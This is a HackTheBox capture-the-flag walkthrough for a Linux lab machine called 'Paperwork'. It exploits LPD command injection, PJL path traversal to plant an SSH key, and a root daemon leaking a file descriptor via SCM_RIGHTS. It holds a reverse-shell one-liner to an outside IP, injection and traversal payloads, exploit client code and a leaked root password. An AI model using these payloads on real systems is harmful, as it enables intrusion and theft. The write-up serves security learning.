# HackTheBox — Paperwork Walkthrough

## Machine Info
- IP: 10.129.248.117
- OS: Linux (Ubuntu, kernel with OpenSSH 10.0p2 / nginx 1.28.0)
- Difficulty: Medium (custom-protocol reverse engineering heavy)

## Summary
Paperwork is built around a fictional "Corporate Digital Archiving Solutions" suite: a hand-rolled LPD (RFC 1179, port 1515) print server and a hand-rolled JetDirect/AppSocket PJL print server (port 9100, localhost-only), both written by the same careless developer, plus a "security" daemon (`paperwork-daemon`) that watches for tampering and — ironically — is itself the fatal flaw. The web app on port 80 discloses the LPD server's Python source via a "download the archive processor" link, revealing a classic shell-injection bug (`subprocess.Popen(f"...{job_name}...", shell=True)`) triggered by a client-controlled LPD job-name field. Exploiting that gives a shell as `lp`. From there, the JetDirect PJL service on `127.0.0.1:9100` (reachable only from localhost, running as user `archivist`) has a path-traversal bug in its virtual printer filesystem implementation, letting `lp` blind-write an SSH public key into `archivist`'s `~/.ssh/authorized_keys`, yielding a clean SSH shell as `archivist` and `user.txt`. Finally, `archivist`'s group membership grants access to a root-owned Unix domain socket (`/run/paperwork/mgmt.sock`) exposed by `paperwork-daemon`; that daemon has an "anti-forensic evidence bundling" feature that, upon detecting suspicious activity in a log file, leaks a `SCM_RIGHTS`-passed file descriptor for a file it opened as root (`/etc/paperwork/admin_pins.conf`) directly to the connecting client — handing over root's plaintext password and completing the compromise.

## Reconnaissance
Full TCP port sweep (`nmap -p- --min-rate 2000`) found exactly three open ports:

| Port | Service | Notes |
|------|---------|-------|
| 22   | OpenSSH 10.0p2 (Ubuntu) | Modern, not the initial vector |
| 80   | nginx 1.28.0 | Redirects to vhost `paperwork.htb` |
| 1515 | Custom | Banner: `"Archive_Printer is ready and printing."` — non-standard, high-value target |

Targeted `-sC -sV` against these three ports confirmed versions and flagged port 1515 as an unrecognized/custom service — exactly the kind of thing worth investigating first, since it's not off-the-shelf software with known CVEs to just look up.

## Enumeration

### Web (port 80, vhost paperwork.htb)
Used `curl --resolve paperwork.htb:80:<IP>` (no root/`/etc/hosts` access available in this environment, so all web requests used `--resolve` or explicit `Host:` headers throughout).

The homepage is an "Intranet | Document Archiving Service" page that explicitly documents its own backend:
- **Protocol:** RFC 1179 (Line Printer Daemon / LPD)
- **Target Queue:** `archive_intake`
- **Internal Processor:** a download link at `/download/archive` labeled `paperwork-archive-v1.02`

Downloading that link returned a ZIP archive (despite the URL/label) containing `server.py` — the full source of the port 1515 LPD server. This is a source-disclosure vulnerability by design (or at least a very generous debugging aid) that trivializes the vulnerability research phase.

nginx itself just reverse-proxies everything to a Flask-style backend on `127.0.0.1:1337` (`/root/staging/CorpoSite/app.py`, root-owned, found later via `/etc/nginx/sites-enabled/`), which serves the archive page and the download endpoint. No other web routes were found via `gobuster`/manual probing (`/robots.txt`, `/api`, `/admin`, `/download/<other names>`, etc. all 404).

### Port 1515 — LPD server (server.py)
The leaked source shows a threaded LPD implementation. Command byte `0x02` = "receive a printer job" (RFC 1179), followed by a queue name, then a "control file" sub-block. The vulnerable code:

```python
def handle_print_job(self, data):
    queue = data[1:].decode().strip()
    if queue not in VALID_QUEUE:          # bug: substring check, not equality
        ...
    ...
    if subcommand == 2:  # Control File
        ...
        job_name = "Unknown"
        for line in decoded_content.split('\n'):
            line = line.strip()
            if line.startswith('J'):
                job_name = line[1:]        # attacker-controlled
                break
        subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

`job_name` comes straight from a client-supplied "control file" line (the LPD job-name directive, conventionally `J<jobname>`) and is interpolated unsanitized into a `shell=True` command string — textbook OS command injection (CWE-78). A single quote in `job_name` breaks out of the quoted `echo` argument and lets us chain arbitrary shell commands with `;`.

A harmless probe (sending command byte `0x03`) confirmed the live service's banner matched the leaked source exactly, validating that the disclosed code was current and unmodified.

## Exploitation (Foothold)

Built a minimal RFC 1179 client (`loot/lpd_exploit.py`) that:
1. Sends `0x02` + `archive_intake\n` (the disclosed queue name) to open a job.
2. Sends a control-file sub-block (`0x02` subcommand) whose content is a single line: `J x'; <command> ; echo 'y` — this breaks out of the single-quoted `'Archive: {job_name}'` string in the vulnerable f-string, chains our command, then reopens a quote so the trailing `' >> /tmp/archive.log` stays syntactically valid.

Fired:
```
python3 loot/lpd_exploit.py 10.129.248.117 1515 'bash -c "bash -i >& /dev/tcp/10.10.17.62/4444 0>&1"'
```
against a netcat listener and landed an interactive-ish shell as `lp` (uid=7). Confirmed the live server's actual `server.py` (readable at `/opt/LPDServer/server.py`, owned `root:lp`) matched the leaked copy exactly, including the extra ack byte after queue acceptance.

Because this exploit needed to be re-fired repeatedly during the engagement (each shot is a one-shot connection), a FIFO-backed netcat listener (`tail -f` feeding a named pipe into `nc -lvnp`) was used to relay follow-up shell commands across tool invocations without losing session state.

## Local Enumeration as `lp`
- No `sudo` installed at all.
- `/etc/passwd` revealed a real user `archivist` (uid 1000, home `/home/archivist`, restrictive `750` permissions — `lp` cannot read into it).
- `ps aux` revealed the full service topology:
  - `paperwork-daemon` (root) — a mystery binary, turned out to be world-readable at `/usr/bin/paperwork-daemon`.
  - `/home/archivist/printer/jetdirect.py 9100 ...` running as `archivist`, bound to `127.0.0.1:9100` only (confirmed via `ss -tulpn`) — unreachable externally, but reachable from our `lp` shell on the box.
  - `/opt/LPDServer/server.py` (the LPD service we already popped), running as `lp`.
- Reading `/usr/bin/paperwork-daemon` (world-readable, root-owned) revealed the entire privesc mechanism up front (see Privilege Escalation below) — it opens `/etc/paperwork/admin_pins.conf` as root at startup, listens on a Unix socket `/run/paperwork/mgmt.sock` (mode `0660`, group `archivist`), and has a "malice detection" feature that leaks root-opened file descriptors via `SCM_RIGHTS` to any connecting client if a monitored log file contains certain trigger words (`FSQUERY`, `FSUPLOAD`, `FSDOWNLOAD`).
- Systemd unit files (`/etc/systemd/system/jetdirect.service`) confirmed `jetdirect.py`'s exact startup arguments and that it runs as `archivist`.
- No SUID binaries beyond stock ones, no writable cron jobs, no other useful world-writable files.

This immediately made the target clear: get code execution or file write access as `archivist` (to reach the `mgmt.sock` group permission), then abuse the `SCM_RIGHTS` leak.

### JetDirect / PJL service (port 9100, localhost-only)
`jetdirect.py`'s source wasn't directly readable via the filesystem (`/home/archivist` permissions blocked it), so its behavior was reverse-engineered by direct protocol interaction, using a custom Python client (`loot/pjl_client.py`) implementing the HP PJL "raw AppSocket" protocol (UEL framing: `\x1b%-12345X`).

Key findings, arrived at through careful protocol probing:
- The service only implements a subset of HP PJL **filesystem** commands (`FSQUERY`, `FSUPLOAD`, `FSDOWNLOAD`, `FSMKDIR`, `FSDIRLIST`) — matching exactly the trigger words `paperwork-daemon` watches for. Commands like `INFO ID` are silently ignored (no response), which caused significant early confusion until confirmed by reading a leaked source fragment (see below).
- Using `FSUPLOAD` with a path-traversal payload (`NAME="0:/jetdirect.py"`), the service's own source code was partially leaked back to the attacker — a huge break, since it revealed the exact internal logic:
  ```python
  class Filesystem:
      def _translate(self, path):
          clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
          return os.path.normpath(os.path.join(self._root, clean))
      def write(self, path, data):
          target = self._translate(path)
          os.makedirs(os.path.dirname(target), exist_ok=True)
          with open(target, "wb") as f: f.write(data)
          return "OK"
  ```
  `_translate()` performs **no containment check** after `os.path.normpath(os.path.join(...))` — classic path traversal (CWE-22). `NAME="0:/../<path>"` escapes the sandboxed `/home/archivist/printer/` directory entirely, and `write()` even auto-creates any missing parent directories.
  - A second, easy-to-miss quirk found in the same leak: `handle_download()` parses the `FSDOWNLOAD` command with the regex `NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)`, which requires **`NAME` to appear before `SIZE`** in the command line — the opposite of the natural/real HP PJL parameter order. Sending `SIZE=... NAME=...` silently fails with `FILEERROR=1`; the fix is `NAME="..." SIZE=...`.

**Operational note:** this service is single-threaded and fragile. Overlapping or malformed connections during protocol probing caused its receive queue to back up with no drain (visible via `ss -tlnp`), effectively wedging it. All interactions were serialized strictly — one connection per request, full response drained, clean close — to avoid an accidental DoS of the target's own service.

Exploited the traversal write to plant an attacker-controlled SSH key:
```
@PJL FSDOWNLOAD NAME="0:/../.ssh/authorized_keys" SIZE=103
<ssh-ed25519 public key bytes>
```
Server responded `OK`. SSH login as `archivist` with the matching private key succeeded immediately:
```
ssh -i loot/ssh/archivist_key archivist@10.129.248.117
```

## User Flag
`user.txt` was directly present in `/home/archivist/user.txt`, readable once logged in as `archivist` via the planted SSH key.

## Privilege Escalation

`archivist` is a member of group `archivist` (gid 1000) — exactly the group granted access to `/run/paperwork/mgmt.sock` (mode `0660`, owner `root:archivist`), the Unix domain socket exposed by `paperwork-daemon`.

Reading `/usr/bin/paperwork-daemon` (world-readable, discovered during `lp`-stage enumeration) revealed its full logic:

```python
admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)   # opened as root at startup
LOG_PATH = "/home/archivist/printer/logs/commands.log"

def scan_for_malice():
    content = open(LOG_PATH).read().upper()
    return any(t in content for t in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"])

def trigger_lockdown(conn):
    log_fd = os.open(LOG_PATH, os.O_RDONLY)
    evidence_bundle = array.array("i", [log_fd, admin_fd])
    conn.sendmsg([b"ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED."],
                 [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])
    ...

# main loop:
if scan_for_malice():
    trigger_lockdown(conn)
else:
    ...  # only a SHA256 hash of the secret is sent, not the raw secret
```

This is the vulnerability: the daemon's own "anti-forensic evidence bundling" security feature — meant to snapshot log evidence for a human to review — instead directly hands the connecting client, via `SCM_RIGHTS` (Unix-socket ancillary-data file descriptor passing), an already-open file descriptor for a file it has no business sharing: `/etc/paperwork/admin_pins.conf` (mode `0600`, `root:root`). Because the file descriptor was opened by the root process itself, receiving it via `SCM_RIGHTS` bypasses all further path-based permission checks — `archivist` can simply `read()` from the fd directly.

**Trigger condition:** `commands.log` merely needs to contain the substring `FSQUERY`, `FSUPLOAD`, or `FSDOWNLOAD` anywhere (case-insensitive). This log file records every raw PJL command sent to the JetDirect service — and by the time privesc research began, it was already saturated with `FSDOWNLOAD`/`FSUPLOAD` entries from the path-traversal testing in the previous step, so no extra poisoning step was even needed.

**Exploit (`loot/scm_rights_client.py`):** connect to `/run/paperwork/mgmt.sock` as `archivist` and call `socket.recvmsg()` with an ancillary buffer sized for `SCM_RIGHTS`:
```python
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")
data, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_SPACE(...))
for cmsg_level, cmsg_type, cmsg_data in ancdata:
    if cmsg_type == socket.SCM_RIGHTS:
        fds = array.array("i"); fds.frombytes(cmsg_data)
        for fd in fds:
            print(os.read(fd, 65536))
```
Running this returned two file descriptors: one for `commands.log`, and one for `/etc/paperwork/admin_pins.conf`, whose content was:
```
ADMIN_PASSWORD=ApparelMortuaryCedar22
```

This turned out to be root's actual login password:
```
echo 'ApparelMortuaryCedar22' | su -c 'cat /root/root.txt' root
```
succeeded immediately — `uid=0(root) gid=0(root) groups=0(root)`.

## Flags
- **user.txt**: obtained via SSH login as `archivist` after planting an SSH public key through the JetDirect path-traversal write (`FSDOWNLOAD` → `~/.ssh/authorized_keys`).
- **root.txt**: obtained via `su root` using the password leaked through the `paperwork-daemon` `SCM_RIGHTS` file-descriptor exposure.

## Lessons & Techniques
- **CWE-78 (OS Command Injection)** — `subprocess.Popen(f"...{user_input}...", shell=True)` is always dangerous, even for "just logging" purposes. This pattern appeared as the very first foothold vector and is one of the most common real-world findings in code review.
- **CWE-22 (Path Traversal)** — a naive `_translate()` that does `os.path.normpath(os.path.join(root, user_path))` without verifying the result still starts with `root` (e.g. via `os.path.commonpath` or `os.path.realpath` comparison) is a recurring bug class in any service that reimplements a "virtual filesystem" or "sandboxed" file API — printer firmware included. Real-world analog: numerous HP JetDirect/PJL CVEs and the well-known [PRET](https://github.com/RUB-NDS/PRET) research into printer filesystem traversal.
- **CWE-402 / SCM_RIGHTS misuse (Exposure of File Descriptor to Unintended Control Sphere)** — passing an already-open, privileged file descriptor across a trust boundary (root → lower-privileged group member) completely bypasses any filesystem permission model, because the access-control decision was already made once, at `open()` time, and is never re-checked. Any Unix-domain-socket service using `SCM_RIGHTS` needs to treat FD-passing as equivalent to handing over root access to whatever that FD represents — "for forensic/debugging convenience" is not a safe justification.
- **World-readable "internal tooling" binaries leak your security model.** `/usr/bin/paperwork-daemon` being world-readable let us read the entire intended privesc mechanism directly from source rather than blind-guessing — a reminder that security-relevant logic living in a plain, readable Python script on disk is effectively public source, regardless of who's "supposed" to run it.
- **Protocol reverse engineering discipline:** where source isn't available, use the target's own primitives against itself — the JetDirect traversal-read of `jetdirect.py`'s own source (via `FSUPLOAD`) was the single most efficient debugging step in the whole engagement, resolving days' worth of blind-guessing about path syntax and parameter ordering in one shot.
- **Respect fragile/home-grown services.** Single-threaded, hand-rolled network daemons (like both custom printer protocol servers here) can wedge completely under malformed or overlapping input — worth keeping interactions serialized and clean even during aggressive protocol fuzzing, to avoid an unintended self-inflicted DoS of the target.
